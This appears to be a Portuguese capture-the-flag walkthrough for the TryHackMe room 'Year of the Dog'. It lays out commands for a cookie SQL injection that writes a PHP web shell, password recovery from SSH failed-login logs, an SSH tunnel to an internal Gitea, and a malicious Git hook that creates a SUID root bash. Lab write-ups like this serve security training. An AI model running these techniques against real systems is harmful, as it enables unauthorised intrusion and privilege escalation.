# Year of the Dog

[Abrir a sala no TryHackMe](https://tryhackme.com/room/yearofthedog)

O caminho passa pelo cookie de uma fila, uma consulta MySQL vulnerável, o registro de tentativas de SSH e um hook do Gitea executado em contêiner. Substitua `<IP>` pelo endereço da Lab Machine. Uma VM própria conectada à VPN é conveniente para manter os arquivos e o histórico, mas a AttackBox do TryHackMe também funciona.

## 1. Encontrar a injeção no cookie

```bash
nmap -Pn -sT -sV -p 22,80 <IP>
curl -i http://<IP>/
```

A resposta apresenta a página `Canis Queue` e define o cookie `id`. Guarde o valor gerado para sua sessão. A página usa esse valor numa consulta SQL. Um apóstrofo provoca erro; uma união com duas colunas mostra a versão MySQL na segunda posição. O [cliente da fila](dog-queue.py) prepara o cookie e executa essas duas verificações:

```bash
python3 dog-queue.py http://<IP> '<ID_DO_COOKIE>' version
python3 dog-queue.py http://<IP> '<ID_DO_COOKIE>' shell
curl -G --data-urlencode 'cmd=id' http://<IP>/dog-shell.php
```

Na segunda chamada, a injeção usa `INTO OUTFILE` para criar `/var/www/html/dog-shell.php`. O código PHP é colocado como terminador hexadecimal da linha, e o teste de `id` deve retornar o usuário `www-data`.

## 2. Descobrir Dylan e a flag de usuário

O diretório pessoal de Dylan contém `work_analysis`, um registro legível pelo usuário do Apache. Procure uma tentativa de login cujo nome de usuário começa com `dylan`:

```bash
curl -G --data-urlencode \
  'cmd=grep "Invalid user dylan" /home/dylan/work_analysis' \
  http://<IP>/dog-shell.php
```

O trecho **depois** de `dylan` no nome inválido corresponde à senha digitada por engano. Entre por SSH com o nome correto e leia a flag:

```bash
ssh dylan@<IP>
id
cat ~/user.txt
ss -lnt
```

O último comando também mostra o Gitea somente em `127.0.0.1:3000`.

## 3. Acessar o Gitea interno

Na sua máquina de ataque, mantenha um túnel SSH em execução:

```bash
ssh -N -L 127.0.0.1:3000:127.0.0.1:3000 dylan@<IP>
```

Abra `http://127.0.0.1:3000` no navegador da máquina de ataque. Registre uma conta temporária e crie nela um repositório de teste com README. No host, Dylan é dono de `/gitea/git/repositories` e pode criar um hook no repositório recém-criado. A pasta `/gitea/gitea` do host aparece como `/data/gitea` no contêiner.

Prepare uma cópia de `bash` no volume compartilhado e um hook `pre-receive` no repositório. Substitua `<USUARIO>` e `<REPO>` pelos nomes usados no Gitea:

```bash
cp /bin/bash /gitea/gitea/dog-bash
cat > /gitea/git/repositories/<USUARIO>/<REPO>.git/hooks/pre-receive.d/10-lab <<'EOF'
#!/bin/sh
sudo -n chown 0:0 /data/gitea/dog-bash
sudo -n chmod 4755 /data/gitea/dog-bash
EOF
chmod +x /gitea/git/repositories/<USUARIO>/<REPO>.git/hooks/pre-receive.d/10-lab
```

O usuário `git` do contêiner pode executar esses comandos com `sudo`. Para disparar o hook, clone o repositório pela porta encaminhada e envie um commit com a conta de teste:

```bash
git clone http://127.0.0.1:3000/<USUARIO>/<REPO>.git
cd <REPO>
git config user.name '<USUARIO>'
git config user.email '<EMAIL_DE_TESTE>'
date > lab.txt
git add lab.txt
git commit -m 'Teste do hook'
git push origin master
```

Se o Git pedir autenticação, use a conta temporária criada no Gitea. Depois do push, confirme no host que `/gitea/gitea/dog-bash` pertence a `root` e tem o bit SUID. Execute a cópia preservando o UID efetivo:

```bash
ls -l /gitea/gitea/dog-bash
/gitea/gitea/dog-bash -p -c 'id; cat /root/root.txt'
```

O `id` deve mostrar `euid=0(root)` antes da flag. Encerre a Lab Machine quando terminar; a conta, o hook e o binário temporários pertencem somente a essa instância.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | User Flag | `THM{OTE...}` |
| 1 | 2 | Root Flag | `THM{Mzl...}` |

## Arquivos auxiliares

- [dog-queue.py](dog-queue.py) - Processa a fila usada na exploração da sala.
